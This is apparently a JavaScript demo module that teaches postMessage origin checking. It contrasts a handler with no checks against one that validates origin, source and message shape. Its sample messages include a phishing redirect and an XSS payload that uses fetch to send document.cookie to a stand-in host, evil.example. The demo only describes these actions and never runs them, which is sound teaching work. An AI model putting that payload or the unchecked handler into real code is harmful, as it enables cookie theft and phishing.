const OK = 'var(--casebook-ok)';
const BAD = 'var(--casebook-critical)';
const HELP = 'https://help.northwind-support.com';
const esc = (s) => String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
const MESSAGES = [
  { from: HELP, who: 'The help widget iframe', trusted: true, data: { type: 'resize', height: 420 } },
  { from: 'https://ads.example.net', who: 'An ad iframe on the same page', trusted: false, data: { type: 'navigate', url: 'https://northwind-login.example.net/' } },
  { from: 'https://evil.example', who: 'A page that opened yours in a popup', trusted: false, data: { type: 'greet', name: '<img src=x onerror="fetch(\'//evil.example/?c=\'+document.cookie)">' } },
  { from: HELP, who: 'The help widget, after a bug on its side', trusted: true, data: { type: 'resize', height: 99999 } },
];

export function initDemo(root) {
  const host = root.querySelector('[data-runner]');
  host.innerHTML = `
    <div class="dk-flex dk-wrap dk-gap-8 dk-mt-12">
      <button class="dk-btn" type="button" data-send>Deliver all four messages</button>
    </div>
    <div class="dk-grid dk-cols-repeat-auto-fit-minmax-230-1fr dk-gap-10 dk-mt-10">
      ${['broken', 'fixed'].map((k) => `
        <div class="dk-p-10 dk-border dk-r-8 dk-fs-12-5 dk-ink dk-min-w-0" data-side="${k}">
          <div class="dk-fw-700 dk-mb-6">${k === 'broken' ? 'No origin check' : 'Origin, source and shape checked'}</div>
          <ol class="dk-m-0 dk-pl-18 dk-lh-15" data-log></ol>
          <div class="dk-mt-8 dk-fw-700" data-sum></div>
        </div>`).join('')}
    </div>
    <p class="dk-m-t8 dk-fs-12-5 dk-muted" data-status role="status"></p>`;

  const frames = {};
  for (const id of ['help', 'ad', 'popup']) {
    const f = document.createElement('iframe');
    f.hidden = true;
    f.tabIndex = -1;
    f.title = `${id} sender`;
    host.append(f);
    frames[id] = f.contentWindow;
  }
  const helpFrame = frames.help;
  const senderOf = (m) => (m.from === HELP ? frames.help : m.from.includes('ads') ? frames.ad : frames.popup);
  const log = (k, html) => host.querySelector(`[data-side="${k}"] [data-log]`).insertAdjacentHTML('beforeend', `<li class="dk-m-b6 dk-break">${html}</li>`);

  function brokenHandler(event) {
    const msg = event.data;
    if (msg.type === 'resize') return `Set the widget height to <code>${esc(msg.height)}px</code>${msg.height > 800 ? ': it now pushes the checkout button off the screen' : ''}`;
    if (msg.type === 'navigate') return `Sent the user to <code>${esc(msg.url)}</code>, a look-alike login page`;
    if (msg.type === 'greet') return `Set <code>innerHTML</code> to the name. The <code>onerror</code> would run and send cookies to evil.example`;
    return 'Ignored';
  }

  function fixedHandler(event) {
    if (event.origin !== HELP || event.source !== helpFrame) return `Ignored: <code>${esc(event.origin)}</code> is not the help widget`;
    const msg = event.data;
    if (msg?.type === 'resize' && Number.isInteger(msg.height) && msg.height >= 100 && msg.height <= 800) return `Set the widget height to <code>${msg.height}px</code>`;
    return `Rejected: <code>${esc(JSON.stringify(msg))}</code> is not a valid message`;
  }

  host.querySelector('[data-send]').addEventListener('click', () => {
    host.querySelectorAll('[data-log]').forEach((l) => { l.innerHTML = ''; });
    const acted = { broken: 0, fixed: 0 };
    const untrustedActed = { broken: 0, fixed: 0 };
    for (const m of MESSAGES) {
      const target = new EventTarget();
      const results = {};
      target.addEventListener('message', (e) => { results.broken = brokenHandler(e); });
      target.addEventListener('message', (e) => { results.fixed = fixedHandler(e); });
      target.dispatchEvent(new MessageEvent('message', { data: m.data, origin: m.from, source: senderOf(m) }));
      for (const k of ['broken', 'fixed']) {
        const did = !/^(Ignored|Rejected)/.test(results[k]);
        const harmful = did && (!m.trusted || (k === 'broken' && m.data.type === 'resize' && m.data.height > 800));
        if (did) acted[k]++;
        if (harmful) untrustedActed[k]++;
        log(k, `<span class="dk-muted">${m.who}, origin <code>${esc(m.from)}</code></span><br><strong style="color:${harmful ? BAD : did ? OK : 'var(--casebook-ink)'};"${harmful ? ' data-mark="bad"' : did ? ' data-mark="ok"' : ''}>${results[k]}</strong>`);
      }
    }
    for (const k of ['broken', 'fixed']) {
      const s = host.querySelector(`[data-side="${k}"] [data-sum]`);
      s.textContent = `Acted on ${acted[k]} of 4. Harmful: ${untrustedActed[k]}.`;
      s.style.color = untrustedActed[k] ? BAD : OK; s.dataset.mark = untrustedActed[k] ? 'bad' : 'ok';
    }
    host.querySelector('[data-status]').textContent = 'Each message is a real MessageEvent with the origin a browser would set. The harmful actions are described, not performed.';
  });
}
